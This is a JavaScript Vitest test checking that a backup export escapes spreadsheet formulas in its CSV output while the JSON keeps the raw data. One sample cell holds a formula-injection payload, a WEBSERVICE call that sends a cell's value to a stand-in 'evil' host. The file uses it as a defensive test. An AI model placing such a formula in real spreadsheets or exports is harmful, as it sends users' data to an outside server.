// @vitest-environment jsdom
// exportRespaldo — el CSV del respaldo no debe contener celdas que una hoja de cálculo lea como fórmula.
import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { exportarRespaldoPrevioABorrado } from "./exportRespaldo";

let blobs;
beforeEach(() => {
  blobs = [];
  globalThis.URL.createObjectURL = vi.fn((b) => { blobs.push(b); return "blob:x"; });
  globalThis.URL.revokeObjectURL = vi.fn();
  vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {});
});
afterEach(() => vi.restoreAllMocks());

const leer = (blob) => new Promise((ok) => { const r = new FileReader(); r.onload = () => ok(r.result); r.readAsText(blob); });

describe("exportarRespaldoPrevioABorrado", () => {
  it("neutraliza fórmulas en el CSV, pero el JSON conserva el dato original", async () => {
    exportarRespaldoPrevioABorrado([
      { cedula: "123", nombre_docente: "=WEBSERVICE(\"http://evil/\"&A1)", resumen: "-cmd", datos: { a: "=1" }, n: -4, vacio: null },
    ], "respaldo");
    const csv = await leer(blobs[0]);
    const json = await leer(blobs[1]);
    expect(csv).toContain(`"'=WEBSERVICE(""http://evil/""&A1)"`);
    expect(csv).toContain(`"'-cmd"`);
    expect(csv).toContain(`"{""a"":""=1""}"`);       // los objetos van como JSON
    expect(csv).toContain(`"-4"`);                       // el número real no cambia
    expect(csv).not.toMatch(/(^|,)"=/m);                 // ninguna celda empieza por =
    expect(JSON.parse(json)[0].nombre_docente).toBe("=WEBSERVICE(\"http://evil/\"&A1)");
  });
});
